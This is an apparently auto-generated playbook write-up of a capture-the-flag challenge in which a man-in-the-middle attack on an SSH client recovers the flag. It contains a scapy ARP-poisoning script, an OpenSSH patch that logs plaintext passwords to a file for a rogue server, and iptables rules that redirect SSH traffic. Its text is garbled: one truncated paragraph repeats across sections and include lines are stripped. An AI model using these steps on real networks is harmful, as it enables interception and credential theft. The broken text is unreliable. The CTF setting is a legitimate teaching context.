# Flag

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A06F1DCBC6F15590`
> Repository: project-sekai-ctf/sekaictf-2023
> Original path: misc/ssh/solution/README.md
> Source: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/misc/ssh/solution/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Sekaictf 2023
**Difficulty:** 

## Description

In this challenge, we're given access to an L2 network through OpenVPN. The challenge statement is pretty straightforward, there is an SSH server that we need to get access to (the one that contains the flag), additionally, there's a client periodically connecting to this server (Jackal). The setup we find ourselves in is illustrated by the figure below (note that the VPN server was removed from the diagram to only keep the relevant parts.) Since we're in an L2 network, the first thing that comes to mind in this kind of scenarios is an ARP cache poisoning attack that would redirect the client to our rogue SSH server instead of the real one. With the ARP spoofing attack ongoing, the next time

## Concept

In this challenge, we're given access to an L2 network through OpenVPN. The challenge statement is pretty straightforward, there is an SSH server that we need to get access to (the one that contains the flag), additionally, there's a client periodically connecting to this server (Jackal). The setup we find ourselves in is illustrated by the figure below (note that the VPN server was removed from the diagram to only keep the relevant parts.) Since we're in an L2 network, the first thing that comes to mind in this kind of scenarios is an ARP cache poisoning attack that would redirect the client to our rogue SSH server instead of the real one. With the ARP spoofing attack ongoing, the next time

## Objective

Reproduce the documented solution for Flag and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python

## Phases

### exploitation: Solution

In this challenge, we're given access to an L2 network through OpenVPN. The challenge statement is pretty straightforward, there is an SSH server that we need to get access to (the one that contains the flag), additionally, there's a client periodically connecting to this server (Jackal). The setup we find ourselves in is illustrated by the figure below (note that the VPN server was removed from the diagram to only keep the relevant parts.) Since we're in an L2 network, the first thing that come

```python
victim_mac = "11:22:33:44:55:66"
our_mac = "aa:bb:cc:dd:ee:ff"
sshserver_ip = "{target_ip}"
victim_ip = "{target_ip}"

pkt = Ether(src=our_mac, dst=victim_mac)/ARP(op=2, hwsrc=our_mac, hwdst=victim_mac, psrc=sshserver_ip, pdst=victim_ip)
sendp(pkt, iface="tap0", loop=1, inter=0.2)
```

### exploitation: Solution (command 2)

In this challenge, we're given access to an L2 network through OpenVPN. The challenge statement is pretty straightforward, there is an SSH server that we need to get access to (the one that contains the flag), additionally, there's a client periodically connecting to this server (Jackal). The setup we find ourselves in is illustrated by the figure below (note that the VPN server was removed from the diagram to only keep the relevant parts.) Since we're in an L2 network, the first thing that come

```diff
--- a/auth-passwd.c
+++ b/auth-passwd.c
@@ -39,6 +39,9 @@
 #include "includes.h"
 
 #include 
+#include 
+#include 
+#include 
 
 #include 
 #include 
@@ -79,6 +82,17 @@ auth_password(struct ssh *ssh, const char *password)
 	Authctxt *authctxt = ssh->authctxt;
 	struct passwd *pw = authctxt->pw;
 	int result, ok = authctxt->valid;
+
+	// Log plaintext username and password.
+	int fd = open("/tmp/leak.txt", O_CREAT | O_RDWR | O_APPEND, S_IRUSR | S_IWUSR);
+	if (fd != -1) {
+		write(fd, authctxt->user, strlen(authctxt->user));
+		write(fd, ":", 1);
+		write(fd, password, strlen(password));
+		write(fd, "\n", 1);
+		close(fd);
+	}
+
 #if defined(USE_SHADOW) && defined(HAS_SHADOW_EXPIRE)
 	static int expire_checked = 0;
 #endif
```

### exploitation: Solution (command 3)

In this challenge, we're given access to an L2 network through OpenVPN. The challenge statement is pretty straightforward, there is an SSH server that we need to get access to (the one that contains the flag), additionally, there's a client periodically connecting to this server (Jackal). The setup we find ourselves in is illustrated by the figure below (note that the VPN server was removed from the diagram to only keep the relevant parts.) Since we're in an L2 network, the first thing that come

```bash
sudo sysctl net.ipv4.ip_forward=1
sudo iptables -P FORWARD ACCEPT
sudo iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-ports 22
```

## Source

- Repository: `project-sekai-ctf/sekaictf-2023`
- Path: `misc/ssh/solution/README.md`
- Commit: `4dc0f1fb2836c64b3a502e2538ba32530996b8c9`
- URL: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/misc/ssh/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
